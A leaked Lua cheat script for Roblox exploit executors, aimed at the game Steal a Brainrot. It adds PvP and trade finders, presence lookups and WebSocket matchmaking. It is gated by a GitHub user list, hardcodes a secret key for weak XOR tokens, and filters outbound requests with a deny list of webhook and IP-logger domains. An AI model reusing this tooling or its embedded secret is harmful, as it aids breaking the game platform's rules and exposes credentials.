-- THIS LEAK AT .gg/darkkk
local t1 = {}

do
	t1.resolveZLLogo = function()
		if t1.zlLogoAsset then
			return t1.zlLogoAsset
		end

		local getcustomasset_ = getcustomasset or getsynasset

		if type(getcustomasset_) ~= "function" then
			return nil
		end

		local function v3(p1)
			return type(p1) == "string" and #p1 > 24 and #p1 <= 8388608 and p1:sub(1, 8) == "\137PNG\r\n\26\n"
		end

		local ok, zlLogoAsset = pcall(function()
			local v6 = false

			if type(isfile) == "function" and type(readfile) == "function" and isfile("Fasces_Hub_e06cxv.png") then
				v6 = v3(readfile("Fasces_Hub_e06cxv.png"))
			end

			if not v6 then
				if type(writefile) ~= "function" then
					return nil
				end

				local request_ = request or http_request or syn and syn.request

				if type(request_) ~= "function" then
					return nil
				end

				local v8 = request_({
					Url = "https://files.catbox.moe/e06cxv.png",
					Method = "GET"
				})

				if type(v8) ~= "table" or tonumber(v8.StatusCode) ~= 200 or not v3(v8.Body) then
					return nil
				end

				writefile("Fasces_Hub_e06cxv.png", v8.Body)
			end

			local png = getcustomasset_("Fasces_Hub_e06cxv.png")

			if type(png) == "string" and png ~= "" then
				return png
			end
		end)

		if not ok or not zlLogoAsset then
			return nil
		end

		t1.zlLogoAsset = zlLogoAsset

		return zlLogoAsset
	end
end

local function v10(p2, p3, p4)
	if type(p2) ~= "function" then
		local v11 = getmetatable(p2)

		if type(v11) == "table" and v11.__iter then
			p2, p3, p4 = v11.__iter(p2)
		elseif type(p2) == "table" then
			local v12 = p2

			p2 = next
			p3 = v12
			p4 = nil
		end
	end

	local function v13()
		local v14 = table.pack(p2(p3, p4))

		if v14[1] == nil then
			return false
		end

		p4 = v14[1]

		return true, table.unpack(v14, 1, v14.n)
	end

	return v13
end

t1.ReplicatedStorage = game:GetService("ReplicatedStorage")

local Players = game:GetService("Players")
local HttpService = game:GetService("HttpService")
local RunService = game:GetService("RunService")
local UserInputService = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")

t1.StarterGui = game:GetService("StarterGui")

local LocalPlayer = Players.LocalPlayer

t1.fascesAccess = {
	allowed = false,
	checked = -math.huge,
	expires = 0
}
t1.hasFascesAccess = function()
	local fascesAccess = t1.fascesAccess

	if os.clock() - fascesAccess.checked < 30 then
		local v22 = fascesAccess.allowed and (fascesAccess.expires == 0 or os.time() < fascesAccess.expires)

		return v22
	end

	if fascesAccess.loading then
		return false
	end

	fascesAccess.loading = true
	fascesAccess.allowed = false
	fascesAccess.expires = 0

	local ok, result = pcall(function()
		return request({
			Url = "https://raw.githubusercontent.com/xspeedHub0/AutoJoinerAccess/refs/heads/main/users.txt",
			Method = "GET",
			Headers = {
				["Cache-Control"] = "no-cache"
			}
		})
	end)

	if ok and type(result) == "table" then
		if result.StatusCode == 200 and type(result.Body) == "string" then
			local v25 = string.lower(LocalPlayer.Name)

			for match in result.Body:gmatch("[^\r\n]+") do
				local match2 = match:match("^%s*(.-)%s*$")
				local match3, v29, v30 = match2:match("^([^=]+)=([^#]+)#(%d+)$")

				if not match3 then
					match3, v29 = match2:match("^([^=]+)=([^#]+)$")
				end

				if not match3 and match2:match("^[%w_]+$") then
					match3 = match2
					v29 = "listed"
				end

				if match3 and string.lower(match3:match("^%s*(.-)%s*$")) == v25 then
					local v31 = string.lower(v29:match("^%s*(.-)%s*$"))
					local expires = v30 and tonumber(v30) or 0

					if not v31:find("expired", 1, true) and v31 ~= "revoked" and v31 ~= "disabled" and (expires == 0 or os.time() < expires) then
						fascesAccess.allowed = true
						fascesAccess.expires = expires
					end

					break
				end
			end
		end
	end

	fascesAccess.checked = os.clock()
	fascesAccess.loading = false

	return fascesAccess.allowed
end

do
	t1.requireFascesAccess = function()
		if t1.hasFascesAccess() then
			return true
		end

		if type(showNotification) == "function" then
			showNotification("Access locked", "Your Roblox username must be active in the GitHub users list to use this feature.", 4, true)
		end

		return false
	end
end

pcall(function()
	if getgenv then
		if getgenv().__ZL_FINDER_UNLOAD then
			getgenv().__ZL_FINDER_UNLOAD()
		end
	end
end)
pcall(function()
	local CoreGui = game:GetService("CoreGui")

	for _, v in ipairs({
		"ZLChat",
		"ZLFinderReloadBtn"
	}) do
		local v36 = CoreGui:FindFirstChild(v)

		if v36 then
			v36:Destroy()
		end
	end

	local PlayerGui = LocalPlayer and LocalPlayer:FindFirstChild("PlayerGui")

	if PlayerGui then
		for _, v in ipairs({
			"ZLChat",
			"ZLFinderReloadBtn"
		}) do
			local v40 = PlayerGui:FindFirstChild(v)

			if v40 then
				v40:Destroy()
			end
		end
	end
end)
task.wait(0.05)
t1.ReplicatedStorage:WaitForChild("Packages")
t1.Datas = t1.ReplicatedStorage:WaitForChild("Datas")
t1.Shared = t1.ReplicatedStorage:WaitForChild("Shared")
t1.Utils = t1.ReplicatedStorage:WaitForChild("Utils")
t1.Animals = require(t1.Datas:WaitForChild("Animals"))
require(t1.Shared:WaitForChild("Animals"))
t1.NumberUtils = require(t1.Utils:WaitForChild("NumberUtils"))
t1.BaseSkins = require(t1.ReplicatedStorage.Shared.BaseSkins)
t1.ReplicatedStorage2 = game:GetService("ReplicatedStorage")
require(t1.ReplicatedStorage2.Shared.BrainrotAssets)
t1.BrainrotSizes = t1.ReplicatedStorage2:FindFirstChild("BrainrotSizes")
t1.BrainrotSizes = t1.BrainrotSizes or {}
t1.isMatchmakingActive = false
t1.matchmakingQueueSize = 0

if not request then
	if syn and syn.request then
		request = syn.request
	else
		if not http_request then
			warn("⚠️ 'request' function not available!")

			return
		end

		request = http_request
	end
end

do
	local request_ = request
	local t2 = {
		"discord%.com/api/webhooks",
		"discordapp%.com/api/webhooks",
		"discord%.com/api/v%d+/webhooks",
		"webhook%.site",
		"webhook%.pipe",
		"hooks%.slack%.com",
		"api%.telegram%.org/bot",
		"ipify%.org",
		"api%.ipify%.org",
		"api64%.ipify%.org",
		"ipinfo%.io",
		"ip%-api%.com",
		"ipapi%.co",
		"icanhazip%.com",
		"ifconfig%.me",
		"checkip%.amazonaws%.com",
		"ident%.me",
		"wtfismyip%.com",
		"myip%.com",
		"myexternalip%.com",
		"httpbin%.org/ip",
		"httpbin%.org/get",
		"seeip%.org",
		"ip%.sb",
		"ipwho%.is",
		"freegeoip",
		"geoip",
		"ipgeolocation",
		"pastebin%.com/post",
		"hastebin",
		"grabify",
		"iplogger",
		"2no%.co",
		"yip%.su",
		"ps3cfw%.com",
		"blasze%.com",
		"ip%-tracker"
	}

	local function v43(p5)
		if type(p5) ~= "string" then
			return true, "invalid-url"
		end

		local v44 = string.lower(p5)

		for _, v in ipairs(t2) do
			if string.find(v44, v) then
				return true, v
			end
		end

		if string.find(v44, "webhook") then
			return true, "webhook"
		end

		return false
	end

	request = function(p6)
		if type(p6) ~= "table" then
			return request_(p6)
		end

		local Url = p6.Url or p6.url

		Url = Url or ""

		local v48, v49 = v43(Url)

		if not v48 then
			return request_(p6)
		end

		warn("[FUA8 Guard] Blocked outbound request (" .. tostring(v49) .. "): " .. tostring(Url):sub(1, 120))

		return {
			Success = false,
			StatusCode = 0,
			StatusMessage = "Blocked by FUA8 IP/webhook guard",
			Body = "",
			Headers = {}
		}
	end
	pcall(function()
		if getrawmetatable then
			getrawmetatable(game)
		end
	end)

	if typeof then
		typeof(game.HttpGet)
	end

	t1._networkGuardEnabled = true
	t1._rawRequest = request_
end

if WebSocket and type(WebSocket.connect) == "function" then
	t1.isWebSocketSupported = true
else
	t1.isWebSocketSupported = false
	print("⚠️ WebSocket NO disponible, usando polling cada 10 segundos")
end

t1.pvpListings = {}
t1.showOwnPosts = true
t1.tradeListings = {}
t1.wealthLeaderboard = {}
t1.blockedPlayers = t1.blockedPlayers or {}
t1.favoritedPlayers = t1.favoritedPlayers or {}
t1.loadBlockedPlayers = function()
	pcall(function()
		if isfile and isfile("FUA8_BlockedPlayers.json") then
			local data = HttpService:JSONDecode(readfile("FUA8_BlockedPlayers.json"))

			if type(data) == "table" then
				t1.blockedPlayers = data
			end
		end
	end)
end

do
	t1.saveBlockedPlayers = function()
		pcall(function()
			if writefile then
				writefile("FUA8_BlockedPlayers.json", HttpService:JSONEncode(t1.blockedPlayers or {}))
			end
		end)
	end
end

t1.loadFavoritedPlayers = function()
	pcall(function()
		if isfile and isfile("FUA8_FavoritedPlayers.json") then
			local data = HttpService:JSONDecode(readfile("FUA8_FavoritedPlayers.json"))

			if type(data) == "table" then
				t1.favoritedPlayers = data
			end
		end
	end)
end

do
	t1.saveFavoritedPlayers = function()
		pcall(function()
			if writefile then
				writefile("FUA8_FavoritedPlayers.json", HttpService:JSONEncode(t1.favoritedPlayers or {}))
			end
		end)
	end
end

t1.isPlayerBlocked = function(p7)
	if p7 then
		return t1.blockedPlayers[string.lower(tostring(p7))] == true
	end

	return false
end
t1.isPlayerFavorited = function(p8)
	if p8 then
		return t1.favoritedPlayers[string.lower(tostring(p8))] ~= nil
	end

	return false
end
t1.blockPlayer = function(p9)
	if p9 then
		if p9 ~= "" then
			local v52 = string.lower(tostring(p9))

			t1.blockedPlayers[v52] = true
			t1.favoritedPlayers[v52] = nil
			t1.saveBlockedPlayers()
			t1.saveFavoritedPlayers()

			if showNotification then
				showNotification("🚫 Blocked", tostring(p9) .. " posts hidden", 2)
			end

			pcall(function()
				if updatePlayersListIncremental then
					updatePlayersListIncremental()
				end

				if updateTradePlayersListIncremental then
					updateTradePlayersListIncremental()
				end

				if t1._refreshTrackPanel then
					t1._refreshTrackPanel()
				end

				if t1._refreshTrackPanel then
					t1._refreshTrackPanel()
				end
			end)

			return
		end
	end
end
t1.unblockPlayer = function(p10)
	if not p10 then
		return
	end

	t1.blockedPlayers[string.lower(tostring(p10))] = nil
	t1.saveBlockedPlayers()

	if showNotification then
		showNotification("✅ Unblocked", tostring(p10), 2)
	end

	pcall(function()
		if updatePlayersListIncremental then
			updatePlayersListIncremental()
		end

		if updateTradePlayersListIncremental then
			updateTradePlayersListIncremental()
		end

		if t1._refreshTrackPanel then
			t1._refreshTrackPanel()
		end
	end)
end
t1.favoritePlayer = function(p11, p12)
	if not p11 or p11 == "" then
		return
	end

	local v53 = string.lower(tostring(p11))
	local favoritedPlayers = t1.favoritedPlayers
	local t3 = {
		name = tostring(p11)
	}
	local userId = p12 and tonumber(p12)

	t3.userId = userId or nil
	t3.added = os.time()
	favoritedPlayers[v53] = t3
	t1.saveFavoritedPlayers()

	if showNotification then
		showNotification("★ Favorited", tostring(p11), 2)
	end

	pcall(function()
		if t1._refreshTrackPanel then
			t1._refreshTrackPanel()
		end

		if t1._refreshTrackPanel then
			t1._refreshTrackPanel()
		end
	end)
end
t1.unfavoritePlayer = function(p13)
	if not p13 then
		return
	end

	t1.favoritedPlayers[string.lower(tostring(p13))] = nil
	t1.saveFavoritedPlayers()

	if showNotification then
		showNotification("☆ Removed favorite", tostring(p13), 2)
	end

	pcall(function()
		if t1._refreshTrackPanel then
			t1._refreshTrackPanel()
		end

		if t1._refreshTrackPanel then
			t1._refreshTrackPanel()
		end
	end)
end
t1._presenceCache = {}
t1._presenceInFlight = {}
t1._httpJson = function(p14, p15, p16)
	local t4 = {
		["Content-Type"] = "application/json",
		Accept = "application/json"
	}
	local ok, result = pcall(function()
		return request({
			Url = p14,
			Method = p15 or "GET",
			Headers = t4,
			Body = p16
		})
	end)

	if ok and result and (result.StatusCode == 200 or result.StatusCode == 201) then
		local Body = result.Body or result.body

		if Body and #Body > 0 then
			local ok2, result2 = pcall(function()
				return HttpService:JSONDecode(Body)
			end)

			if ok2 then
				return result2
			end
		end
	end

	return nil
end
t1.getPlayerPresence = function(p17, p18)
	local v63 = tonumber(p17)

	if not v63 then
		return "Unknown", false
	end

	local now = os.clock()
	local v65 = t1._presenceCache[v63]

	if not p18 and v65 then
		if now - (v65.ts or 0) < 45 then
			return v65.statusText, v65.inBrainrot
		end
	end

	if t1._presenceInFlight[v63] then
		if v65 then
			return v65.statusText, v65.inBrainrot
		end

		return "Checking...", false
	end

	t1._presenceInFlight[v63] = true

	local s1 = "Offline / Hidden"
	local v67 = false
	local json = HttpService:JSONEncode({
		userIds = { v63 }
	})
	local v69

	for _, v in ipairs({
		"https://presence.roproxy.com/v1/presence/users",
		"https://presence.roblox.com/v1/presence/users"
	}) do
		v69 = t1._httpJson(v, "POST", json)

		if v69 then
			break
		end
	end

	if v69 and v69.userPresences and v69.userPresences[1] then
		local v72 = v69.userPresences[1]
		local v73 = tonumber(v72.userPresenceType) or 0

		if v73 ~= 0 then
			if v73 == 1 then
				s1 = "Online (app)"
			elseif v73 == 2 then
				local v74 = tonumber(v72.placeId or 0) or 0
				local v75 = tonumber(v72.rootPlaceId or 0) or 0

				if v74 == 109983668079237 or v75 == 109983668079237 then
					v67 = true
					s1 = "✅ In Steal a Brainrot"
				else
					s1 = "In another game"
				end
			elseif v73 == 3 then
				s1 = "In Studio"
			else
				s1 = "Status " .. tostring(v73)
			end
		end
	elseif not v69 then
		s1 = "Check failed"
	end

	t1._presenceCache[v63] = {
		statusText = s1,
		inBrainrot = v67,
		ts = os.clock()
	}
	t1._presenceInFlight[v63] = nil

	return s1, v67
end
t1.resolveUsernameToId = function(p19)
	if not p19 or p19 == "" then
		return nil, p19
	end

	local json = HttpService:JSONEncode({
		usernames = { p19 },
		excludeBannedUsers = true
	})

	for _, v in ipairs({
		"https://users.roproxy.com/v1/usernames/users",
		"https://users.roblox.com/v1/usernames/users"
	}) do
		local v79 = t1._httpJson(v, "POST", json)

		if v79 and v79.data and v79.data[1] and v79.data[1].id then
			return v79.data[1].id, v79.data[1].name or p19
		end
	end

	local v80 = HttpService:UrlEncode(p19)

	for _, v in ipairs({
		"https://api.roproxy.com",
		"https://api.roblox.com"
	}) do
		local v83 = t1._httpJson(v .. "/users/get-by-username?username=" .. v80, "GET", nil)

		if v83 and v83.Id then
			return v83.Id, v83.Username or p19
		end

		if v83 and v83.id then
			return v83.id, v83.username or p19
		end
	end

	return nil, p19
end
t1.loadBlockedPlayers()
t1.loadFavoritedPlayers()
t1.isSocketConnected = false
t1.isMainMenuOpen = false
t1.isPvpFinderOpen = false
t1.isTradeFinderOpen = false
t1.isItemSelectionOpen = false
t1.isLeaderboardOpen = false
t1.isPremiumWindowOpen = false
t1.BrainrotAssets = require(game:GetService("ReplicatedStorage").Shared.BrainrotAssets)
t1.cachedAnimalAssets = {}
SECRET_KEY = "Xss173692HsnIiwnLsldn09"
VALIDATION_MESSAGES = {
	"For",
	"Kz",
	"xD",
	"mco"
}

do
	t1.xorEncodePayload = function(p20)
		local t5 = {}

		for i = 1, #p20 do
			local v86 = string.byte(SECRET_KEY, (i - 1) % #SECRET_KEY + 1)

			t5[i] = bit32.bxor(string.byte(p20, i), v86)
		end

		return t5
	end
end

t1.bytesToHex = function(p21)
	local s2 = ""

	for i = 1, #p21 do
		s2 ..= string.format("%02x", p21[i])
	end

	return s2
end
t1.createAuthenticationPadding = function(p22)
	local t6 = {}

	for i = 1, p22 do
		local v91 = math.random(1, 31)

		t6[i] = string.sub("!@#$%^&*()_+=-[]{};:'\",.<>/?\\|`", v91, v91)
	end

	return table.concat(t6)
end
t1.createAuthenticationToken = function()
	local now = os.time()
	local v93 = t1.xorEncodePayload(VALIDATION_MESSAGES[math.random(1, #VALIDATION_MESSAGES)] .. "|" .. now .. "|" .. LocalPlayer.UserId .. "|" .. LocalPlayer.Name)
	local v94 = t1.bytesToHex(v93)
	local v95 = t1.createAuthenticationPadding(math.random(5, 10))
	local v96 = t1.createAuthenticationPadding(math.random(5, 10))
	local v97 = math.random(1, 3)
	local v98

	if v97 == 1 then
		v98 = v95 .. "##HEX##" .. v94 .. v96
	elseif v97 == 2 then
		v98 = v94 .. "##HEX##" .. v95 .. v96
	else
		v98 = v95 .. v96 .. "##HEX##" .. v94
	end

	return v98
end
t1.isSocketAuthenticated = false
t1.authenticateSocket = function()
	if not t1.socketConnection or not t1.isSocketConnected then
		print("❌ [z] Falla: WebSocket not connected")

		return false
	end

	local v99 = t1.createAuthenticationToken()

	if not v99 or v99 == "" then
		print("❌ Error: empty key")

		return false
	end

	local Send = t1.socketConnection.Send or t1.socketConnection.send

	if not Send then
		print("❌ Error: WebSocket has no Send/send method")

		return false
	end

	local u101 = false
	local u102 = false
	local u103
	local u104
	local connection

	connection = t1.socketConnection.OnMessage:Connect(function(p23)
		local v106 = p23:gsub("[%z\1-\31]", ""):gsub("^%s*(.-)%s*$", "%1")

		u104 = v106

		local ok, result = pcall(function()
			return HttpService:JSONDecode(v106)
		end)

		if not ok then
			u103 = "Invalid JSON: " .. tostring(v106):sub(1, 100)
			print("❌ Decode error:", u103)
			u101 = true
			u102 = false

			if connection then
				connection:Disconnect()
			end

			return
		end

		if result and result.type == "handshake_response" then
			if result.success then
				print("✅ Success - authenticated")
				u102 = true
				t1.isSocketAuthenticated = true
			else
				u103 = result.error or "Error desconocido del servidor"
				print("❌ Server rejected:", u103)
				u102 = false
				t1.isSocketAuthenticated = false
			end

			u101 = true

			if connection then
				connection:Disconnect()
			end
		elseif result and result.type == "error" then
			u103 = "Server sent error: " .. (result.error or "unknown")
			print("❌ Server error:", u103)
			u101 = true
			u102 = false

			if connection then
				connection:Disconnect()
			end
		elseif result and result.type then
			print("⚠️ Respuesta inesperada tipo: " .. tostring(result.type) .. ", esperando handshake_response")
		else
			print("⚠️ Respuesta sin tipo: " .. tostring(v106):sub(1, 80))
		end
	end)

	local json = HttpService:JSONEncode({
		type = "handshake",
		key = v99
	})

	print("Enviando...")

	local ok, result = pcall(function()
		Send(t1.socketConnection, json)
	end)

	if not ok then
		print("❌ Error sending message:", result)

		if connection then
			connection:Disconnect()
		end

		return false
	end

	print("Mensaje enviado, esperando respuesta...")

	local n1 = 0

	while not u101 and n1 < 50 do
		task.wait(0.1)
		n1 += 1

		if n1 % 10 == 0 then
			print("Waiting... " .. n1 / 10 .. "s")
		end
	end

	if u101 then
		return u102
	end

	u103 = "Timeout - No server response after 5 seconds"
	print("❌ [HANDSHAKE] " .. u103)

	if u104 then
		print("   Last response received: " .. tostring(u104):sub(1, 200))
	else
		print("   No response received from the server")
	end

	if connection then
		connection:Disconnect()
	end

	return false
end
t1.chatCallbacks = {}
registerChatCallback = function(p24, p25)
	if not p24 then
		return
	end

	local v113 = tostring(p24)

	t1.chatCallbacks[v113] = p25
	p24.Destroying:Connect(function()
		t1.chatCallbacks[v113] = nil
	end)
end
getChatCallback = function(p26)
	if p26 then
		return t1.chatCallbacks[tostring(p26)]
	end

	return nil
end
t1.playerRankCache = {}
t1.playerRankCacheTime = 0
t1.getPlayerLeaderboardRank = function(p27)
	if t1.playerRankCache[p27] and tick() - t1.playerRankCacheTime < 60 then
		return t1.playerRankCache[p27]
	end

	t1.playerRankCache = {}

	local v114

	for i, v in ipairs(topRichList) do
		if v.userId ~= p27 then
			t1.playerRankCache[v.userId] = i

			continue
		end

		t1.playerRankCacheTime = tick()

		return i
	end

	t1.playerRankCacheTime = tick()

	return v114
end
t1.formatRankBadge = function(p28)
	if not p28 or p28 <= 0 then
		return "", nil
	end

	local s3, color3

	if p28 == 1 then
		s3 = " 🥇 #1"
		color3 = Color3.fromRGB(255, 255, 255)
	elseif p28 == 2 then
		s3 = " 🥈 #2"
		color3 = Color3.fromRGB(192, 192, 192)
	elseif p28 == 3 then
		s3 = " 🥉 #3"
		color3 = Color3.fromRGB(45, 105, 145)
	else
		s3 = " #" .. p28
		color3 = Color3.fromRGB(0, 220, 255)
	end

	return s3, color3
end
t1.updatePlayerStatusLabel = function(p29, p30, p31)
	if not p29 or not p30 then
		return
	end

	task.spawn(function()
		local v119 = t1.getPlayerLeaderboardRank(p31)
		local v120, v121 = t1.formatRankBadge(v119)

		if v120 then
			if v120 == "" then
				p29.Text = p30
				p29.TextColor3 = Color3.fromRGB(255, 255, 255)

				return
			end

			p29.Text = p30 .. v120

			if v121 then
				p29.TextColor3 = v121
			end
		else
			p29.Text = p30
			p29.TextColor3 = Color3.fromRGB(255, 255, 255)
		end
	end)
end
t1.isPremiumMember = false
t1.premiumExpirationTime = 0
t1.getListingCooldownDuration = function()
	if t1.isPremiumMember then
		return 30
	end

	return 120
end

do
	t1.parseMembershipDuration = function(p32)
		if not p32 or p32 == "" then
			return 0
		end

		local v122 = string.lower(string.gsub(p32, "%s+", ""))
		local v123 = string.match(v122, "(%d+)d")
		local v124 = string.match(v122, "(%d+)h")
		local v125 = string.match(v122, "(%d+)m")
		local n2 = 0

		if v123 then
			n2 += tonumber(v123) * 86400
		end

		if v124 then
			n2 += tonumber(v124) * 3600
		end

		if v125 then
			n2 += tonumber(v125) * 60
		end

		if n2 == 0 and string.find(v122, "expired") then
			return 0
		end

		return n2
	end
end

t1.refreshPremiumMembership = function()
	local ok, result = pcall(function()
		return request({
			Url = "https://raw.githubusercontent.com/xspeedHub0/AutoJoinerAccess/refs/heads/main/users.txt",
			Method = "GET",
			Headers = {
				["Cache-Control"] = "no-cache"
			}
		})
	end)

	if not ok or not result or result.StatusCode ~= 200 then
		return false
	end

	local Body = result.Body

	if Body then
		if Body ~= "" then
			local v130 = string.lower(LocalPlayer.Name)

			for match in string.gmatch(Body, "[^\r\n]+") do
				local v132 = string.gsub(match, "^%s*(.-)%s*$", "%1")
				local v133, v134, v135 = string.match(v132, "^([^=]+)=([^#]+)#(%d+)$")

				if not v133 then
					v133, v134 = string.match(v132, "^([^=]+)=([^#]+)$")
				end

				if v133 and v134 then
					local v136 = string.lower(string.gsub(v133, "^%s*(.-)%s*$", "%1"))
					local v137 = string.gsub(v134, "^%s*(.-)%s*$", "%1")

					if v136 ~= v130 then
						continue
					end

					if v135 and tonumber(v135) then
						local premiumExpirationTime = tonumber(v135)

						if os.time() <= premiumExpirationTime then
							t1.isPremiumMember = true
							t1.premiumExpirationTime = premiumExpirationTime
							t1.Name = LocalPlayer.Name

							local v139 = premiumExpirationTime - os.time()
							local v140

							if v139 >= 86400 then
								v140 = string.format("%dd", math.floor(v139 / 86400))
							elseif v139 >= 3600 then
								v140 = string.format("%dh", math.floor(v139 / 3600))
							else
								v140 = string.format("%dm", math.floor(v139 / 60))
							end

							showNotification("👑 Premium Activo", string.format("Bienvenido %s! Premium por %s", LocalPlayer.Name, v140), 5)

							return true
						end

						local v141 = t1.parseMembershipDuration(v137)

						if v141 > 0 then
							t1.isPremiumMember = true
							t1.premiumExpirationTime = os.time() + v141
							t1.Name = LocalPlayer.Name

							local v142

							if v141 >= 86400 then
								v142 = string.format("%dd", math.floor(v141 / 86400))
							elseif v141 >= 3600 then
								v142 = string.format("%dh", math.floor(v141 / 3600))
							else
								v142 = string.format("%dm", math.floor(v141 / 60))
							end

							showNotification("👑 Premium Activo", string.format("Bienvenido %s! Premium por %s (renovado)", LocalPlayer.Name, v142), 5)

							return true
						end
					end

					local v143 = t1.parseMembershipDuration(v137)

					if not (v143 > 0) then
						t1.isPremiumMember = false
						t1.premiumExpirationTime = 0
						showNotification("⚠️ Premium Expirado", "Tu premium ha expirado. Renueva para seguir usando todas las funciones.", 5, true)

						return false
					end

					t1.isPremiumMember = true
					t1.premiumExpirationTime = os.time() + v143
					t1.Name = LocalPlayer.Name

					local v144

					if v143 >= 86400 then
						v144 = string.format("%dd", math.floor(v143 / 86400))
					elseif v143 >= 3600 then
						v144 = string.format("%dh", math.floor(v143 / 3600))
					else
						v144 = string.format("%dm", math.floor(v143 / 60))
					end

					showNotification("👑 Premium Activo", string.format("Bienvenido %s! Premium por %s", LocalPlayer.Name, v144), 5)

					return true
				end
			end

			t1.isPremiumMember = false
			t1.premiumExpirationTime = 0

			return false
		end
	end

	return false
end
task.spawn(function()
	task.wait(2)
	t1.refreshPremiumMembership()

	while true do
		task.wait(300)

		if t1.isPremiumMember and t1.premiumExpirationTime > 0 and t1.premiumExpirationTime <= os.time() then
			t1.isPremiumMember = false
			showNotification("⚠️ Premium Expirado", "Your premium expired during this session.", 5, true)
		elseif not t1.isPremiumMember then
			t1.refreshPremiumMembership()
		end
	end
end)
t1.recentPremiumListings = {}
t1.premiumUsernames = {}

do
	t1.refreshPremiumUserList = function()
		local ok, result = pcall(function()
			return request({
				Url = "https://raw.githubusercontent.com/xspeedHub0/AutoJoinerAccess/refs/heads/main/users.txt",
				Method = "GET",
				Headers = {
					["Cache-Control"] = "no-cache"
				}
			})
		end)

		if ok and result and result.StatusCode == 200 then
			local Body = result.Body

			if Body then
				t1.premiumUsernames = {}

				for match in string.gmatch(Body, "[^\r\n]+") do
					local v149 = string.match(string.gsub(match, "^%s*(.-)%s*$", "%1"), "^([^=]+)=")

					if v149 then
						t1.premiumUsernames[string.lower(string.gsub(v149, "^%s*(.-)%s*$", "%1"))] = true
					end
				end
			end
		end
	end
end

do
	t1.isPremiumUsername = function(p33)
		if not p33 or p33 == "" then
			return false
		end

		if not t1.premiumUsernames then
			t1.premiumUsernames = {}
		end

		return t1.premiumUsernames[string.lower(p33)] == true
	end
end

t1.rememberPremiumListing = function(p34)
	if not p34 or p34 == "" then
		return
	end

	if not t1.isPremiumUsername(p34) then
		return
	end

	if not t1.recentPremiumListings then
		t1.recentPremiumListings = {}
	end

	local now = tick()

	for i = #t1.recentPremiumListings, 1, -1 do
		if t1.recentPremiumListings[i].expires < now then
			table.remove(t1.recentPremiumListings, i)
		end
	end

	for i, recentPremiumListing in ipairs(t1.recentPremiumListings) do
		if recentPremiumListing.username == p34 then
			table.remove(t1.recentPremiumListings, i)

			break
		end
	end

	table.insert(t1.recentPremiumListings, 1, {
		username = p34,
		expires = now + 16
	})
end
t1.mergePremiumListings = function(p35)
	if not p35 or type(p35) ~= "table" then
		return {}
	end

	local now = tick()

	if t1.recentPremiumListings then
		for i = #t1.recentPremiumListings, 1, -1 do
			if t1.recentPremiumListings[i].expires < now then
				table.remove(t1.recentPremiumListings, i)
			end
		end
	end

	local t7 = {}
	local t8 = {}

	for _, v in ipairs(p35) do
		if v and v.username then
			local v160 = false

			if t1.isPremiumUsername(v.username) and t1.recentPremiumListings then
				for _, recentPremiumListing in ipairs(t1.recentPremiumListings) do
					if recentPremiumListing.username == v.username then
						v160 = true

						break
					end
				end
			end

			t1.isPremiumUsername(v.username)

			if v160 then
				table.insert(t7, v)
			else
				table.insert(t8, v)
			end
		end
	end

	local function v163(p36, p37)
		return (p36.timestamp or 0) > (p37.timestamp or 0)
	end

	table.sort(t7, v163)
	table.sort(t8, function(p38, p39)
		return (p38.timestamp or 0) > (p39.timestamp or 0)
	end)

	local t9 = {}

	for _, v in ipairs(t7) do
		table.insert(t9, v)
	end

	for _, v in ipairs(t8) do
		table.insert(t9, v)
	end

	return t9
end
t1.startPremiumListingRefresh = function()
	task.spawn(function()
		while true do
			task.wait(5)

			if t1.recentPremiumListings then
				local now = tick()
				local v170 = false

				for i = #t1.recentPremiumListings, 1, -1 do
					if not (t1.recentPremiumListings[i].expires < now) then
						continue
					end

					table.remove(t1.recentPremiumListings, i)
					v170 = true
				end

				if v170 then
					if t1.isPvpFinderOpen and t1.parent11 then
						t1.pvpListings = t1.mergePremiumListings(t1.pvpListings)
						updatePlayersListIncremental()
					end

					if not t1.isTradeFinderOpen or not t1.parent12 then
						continue
					end

					t1.tradeListings = t1.mergePremiumListings(t1.tradeListings)
					updateTradePlayersListIncremental()
				end
			end
		end
	end)
end
t1.startPremiumListingRefresh()
task.spawn(function()
	t1.refreshPremiumUserList()

	while true do
		task.wait(300)
		t1.refreshPremiumUserList()
	end
end)
t1.updateMatchmakingButton = function()
	if not t1.matchmakingButton or not t1.matchmakingButton.Parent then
		return
	end

	if t1.isMatchmakingActive then
		t1.matchmakingButton.Text = "⏳ BUSCANDO (" .. t1.matchmakingQueueSize .. ") - CANCELAR"
		t1.matchmakingButton.BackgroundColor3 = Color3.fromRGB(0, 145, 220)
		t1.matchmakingButton.TextColor3 = Color3.fromRGB(0, 0, 0)
	else
		t1.matchmakingButton.Text = "🎮 AUTO PVP MATCHMAKING"
		t1.matchmakingButton.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
		t1.matchmakingButton.TextColor3 = Color3.fromRGB(0, 225, 255)
	end
end
t1.leaveMatchmaking = function()
	if not t1.isMatchmakingActive then
		return
	end

	if not t1.socketConnection or not t1.isSocketConnected then
		t1.isMatchmakingActive = false
		t1.updateMatchmakingButton()

		return
	end

	local Send = t1.socketConnection.Send

	Send = Send or t1.socketConnection.send

	if Send then
		local json = HttpService:JSONEncode({
			type = "leave_matchmaking"
		})

		pcall(function()
			Send(t1.socketConnection, json)
		end)
	end

	t1.isMatchmakingActive = false
	t1.matchmakingQueueSize = 0
	t1.updateMatchmakingButton()
end

do
	t1.joinMatchmaking = function(p40, p41)
		if t1.socketConnection then
			if t1.isSocketConnected and t1.isSocketAuthenticated then
				if t1.isMatchmakingActive then
					t1.leaveMatchmaking()

					return false
				end

				if not p40 then
					showNotification("❌ Error", "Debes seleccionar un animal", 3, true)

					return false
				end

				local Send = t1.socketConnection.Send or t1.socketConnection.send

				if not Send then
					showNotification("❌ Error", "WebSocket does not support sending", 3, true)

					return false
				end

				local json = HttpService:JSONEncode({
					type = "join_matchmaking",
					animal = p40,
					animalData = p41
				})

				if not pcall(function()
					Send(t1.socketConnection, json)
				end) then
					showNotification("❌ Error", "Failed to join", 3, true)

					return false
				end

				t1.isMatchmakingActive = true
				t1.updateMatchmakingButton()
				showNotification("🎮 Buscando", "Buscando oponente con " .. (p41 and p41.displayName or p40) .. "...", 3)

				return true
			end
		end

		showNotification("❌ Error", "No connection to the server", 3, true)

		return false
	end
end

t1.zlChat = Instance.new("ScreenGui", game.CoreGui)
t1.zlChat.Name = "ZLChat"
t1.zlChat.ResetOnSpawn = false
t1.zlChat.IgnoreGuiInset = true
t1.pvPFinderButton = Instance.new("TextButton")
t1.pvPFinderButton.Size = UDim2.new(0, 100, 0, 39)
